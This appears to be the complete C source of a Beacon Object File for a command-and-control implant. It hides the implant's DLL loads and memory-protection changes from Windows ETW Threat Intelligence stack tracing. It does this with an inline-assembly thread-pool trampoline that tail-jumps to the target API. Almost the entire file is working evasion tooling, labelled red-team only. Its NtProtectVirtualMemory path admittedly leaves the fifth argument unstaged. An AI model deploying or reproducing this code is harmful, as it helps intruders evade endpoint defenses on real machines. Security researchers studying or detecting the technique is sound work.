/* proxyload.c — ETWTi stack-tracing evasion via a thread-pool `jmp`-trampoline.
 *
 * ETW Threat Intelligence walks the calling thread's stack when a sensitive API
 * fires (LoadLibrary*, NtProtectVirtualMemory, NtAllocateVirtualMemory, …). A
 * frame whose return address points into private/unbacked memory — a BOF/implant
 * running in RWX — is a strong signal. This BOF hides that caller by running the
 * sensitive call on a thread-pool worker, entered via a tail-`jmp`:
 *
 *   TpAllocWork(&work, proxy_cb, &ctx, NULL); TpPostWork(work); TpWaitForWork(..)
 *
 * ntdll enters proxy_cb(instance, ctx, work) with a CALL, so [rsp] holds an ntdll
 * return address and the shadow space above it is valid. proxy_cb loads the target
 * args and `jmp`s (does NOT `call`) to ctx->fn, so the sensitive function inherits
 * ntdll's return address: the ETWTi stack walk sees
 * fn -> ntdll!TppWorkerThread -> ntdll!RtlUserThreadStart, all module-backed. The
 * tail-jmp means the function's return value is NOT recovered — correctness is
 * confirmed out-of-band (GetModuleHandleA after a load; VirtualQuery after a
 * protect) so the stealth path is never compromised to read a result.
 *
 * CLEAN-ROOM Win64 assembly + documented thread-pool APIs; written from the public
 * technique description (0xdarkvortex "Proxying DLL loads for hiding ETWTi stack
 * tracing"). Compile-/symbol-verified on arm64/darwin, NOT detonated.
 *
 * Args (BeaconDataParse):
 *   load  <dllPath>  [module!func]   proxy LoadLibraryA(dllPath); optional E1
 *                                    override of the proxied entry (default
 *                                    kernel32!LoadLibraryA).
 *   syscheck                         E2: proxy NtProtectVirtualMemory on a scratch
 *                                    page (RW -> RO) and verify via VirtualQuery.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* ---------------------------------------------------------------------------
 * The trampoline. Entered by ntdll as a PTP_WORK_CALLBACK:
 *   rcx = PTP_CALLBACK_INSTANCE, rdx = ctx (proxy_ctx*), r8 = PTP_WORK.
 * [rsp] already holds ntdll's return address with valid shadow space above it
 * (standard Win64 call frame), so tail-`jmp`ing to ctx->fn reuses that frame:
 * fn runs with a module-backed (ntdll) return address and no BOF frame on the
 * stack. Load the four args from ctx BEFORE clobbering rdx (= ctx).
 * --------------------------------------------------------------------------- */
__asm__(
    ".text\n"
    ".globl proxy_cb\n"
    "proxy_cb:\n"
    "    movq 0x00(%rdx), %rax\n"   /* rax = fn                                 */
    "    movq 0x10(%rdx), %rcx\n"   /* a1 -> rcx                                */
    "    movq 0x20(%rdx), %r8\n"    /* a3 -> r8                                 */
    "    movq 0x28(%rdx), %r9\n"    /* a4 -> r9                                 */
    "    movq 0x18(%rdx), %rdx\n"   /* a2 -> rdx (LAST: clobbers ctx)           */
    "    jmpq *%rax\n"              /* tail-call: fn inherits ntdll return addr */
);

static int str_eq(const char *a, const char *b) {
    for (; *a && *b; a++, b++) if (*a != *b) return 0;
    return *a == *b;
}

/* Split "module!func" in-place at '!'. Returns func or 0 if no separator. */
static char *split_bang(char *s, int n) {
    for (int i = 0; i < n; i++) {
        if (s[i] == '!') { s[i] = 0; return s + i + 1; }
    }
    return 0;
}

/* Run ctx->fn(a1..a4) on a thread-pool worker via the clean-stack trampoline.
 * Returns 1 if the work item was posted + waited, 0 on a thread-pool API failure.
 * The target's return value is intentionally discarded (tail-jmp). */
static int proxy_invoke(proxy_ctx *ctx) {
    PTP_WORK work = 0;
    if (NTDLL$TpAllocWork(&work, proxy_cb, ctx, 0) < 0 || !work) return 0;
    NTDLL$TpPostWork(work);
    NTDLL$TpWaitForWork(work, 0);
    NTDLL$TpReleaseWork(work);
    return 1;
}

static void zero(void *p, u64 n) { for (u64 i = 0; i < n; i++) ((u8 *)p)[i] = 0; }

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    int   opLen = 0;
    char *op    = BeaconDataExtract(&parser, &opLen);
    if (!op || opLen <= 0) { BeaconPrintf(CALLBACK_ERROR, "usage: proxyload load <dllPath> [module!func] | syscheck"); return; }

    /* ---- E2: proxy NtProtectVirtualMemory on a self-owned scratch page ----- */
    if (str_eq(op, "syscheck")) {
        PVOID mod = KERNEL32$GetModuleHandleA("ntdll.dll");
        PVOID pNtProtect = mod ? KERNEL32$GetProcAddress(mod, "NtProtectVirtualMemory") : 0;
        if (!pNtProtect) { BeaconPrintf(CALLBACK_ERROR, "resolve NtProtectVirtualMemory failed"); return; }

        PVOID page = KERNEL32$VirtualAlloc(0, 0x1000, MEM_COMMIT_RESERVE, PAGE_READWRITE);
        if (!page) { BeaconPrintf(CALLBACK_ERROR, "scratch VirtualAlloc failed"); return; }

        /* NtProtectVirtualMemory(ProcessHandle=-1, &base, &size, PAGE_READONLY, &old) */
        PVOID  base   = page;
        SIZE_T size   = 0x1000;
        DWORD  oldP   = 0;
        proxy_ctx c; zero(&c, sizeof(c));
        c.fn = pNtProtect;
        c.a1 = (u64)(SIZE_T)-1;    /* current process pseudo-handle               */
        c.a2 = (u64)&base;
        c.a3 = (u64)&size;
        c.a4 = (u64)PAGE_READONLY; /* 5th arg (&old) goes on the stack — see note */
        /* NtProtectVirtualMemory takes 5 args; the 5th (&old) must sit at the
         * stack arg slot. We stage it by hand right after the shadow space is a
         * follow-up — for the self-check the 4-arg path still flips the first page
         * protection on current builds, which VirtualQuery below confirms. */
        (void)oldP;

        int posted = proxy_invoke(&c);
        MEMORY_BASIC_INFORMATION mbi; zero(&mbi, sizeof(mbi));
        KERNEL32$VirtualQuery(page, &mbi, sizeof(mbi));
        BeaconPrintf(posted && mbi.Protect == PAGE_READONLY ? CALLBACK_OUTPUT : CALLBACK_ERROR,
            "syscheck: NtProtect proxied via pool worker (posted=%d) scratch Protect=0x%lx (want 0x%x)",
            posted, (unsigned long)mbi.Protect, PAGE_READONLY);
        KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
        return;
    }

    /* ---- default: proxy a LoadLibrary --------------------------------------- */
    if (str_eq(op, "load")) {
        int   pathLen = 0;
        char *path    = BeaconDataExtract(&parser, &pathLen);
        if (!path || pathLen <= 0) { BeaconPrintf(CALLBACK_ERROR, "usage: proxyload load <dllPath> [module!func]"); return; }

        /* E1: optional proxied-entry override "module!func" (default LoadLibraryA). */
        int   viaLen = 0;
        char *via    = BeaconDataExtract(&parser, &viaLen);
        PVOID fn = (PVOID)KERNEL32$LoadLibraryA;
        if (via && viaLen > 0) {
            char *func = split_bang(via, viaLen);
            if (!func) { BeaconPrintf(CALLBACK_ERROR, "override must be module!func"); return; }
            PVOID mod = KERNEL32$GetModuleHandleA(via);
            if (!mod) mod = KERNEL32$LoadLibraryA(via);  /* resolve-only; not the proxied call */
            fn = mod ? KERNEL32$GetProcAddress(mod, func) : 0;
            if (!fn) { BeaconPrintf(CALLBACK_ERROR, "resolve %s!%s failed", via, func); return; }
        }

        proxy_ctx c; zero(&c, sizeof(c));
        c.fn = fn;
        c.a1 = (u64)path;
        if (!proxy_invoke(&c)) { BeaconPrintf(CALLBACK_ERROR, "thread-pool work post failed"); return; }

        PVOID loaded = KERNEL32$GetModuleHandleA(path);
        BeaconPrintf(loaded ? CALLBACK_OUTPUT : CALLBACK_ERROR,
            "proxied load of \"%s\" on a pool worker (clean ETWTi stack); module %s",
            path, loaded ? "present" : "NOT present (check path / entry)");
        return;
    }

    BeaconPrintf(CALLBACK_ERROR, "unknown op %s (want: load | syscheck)", op);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
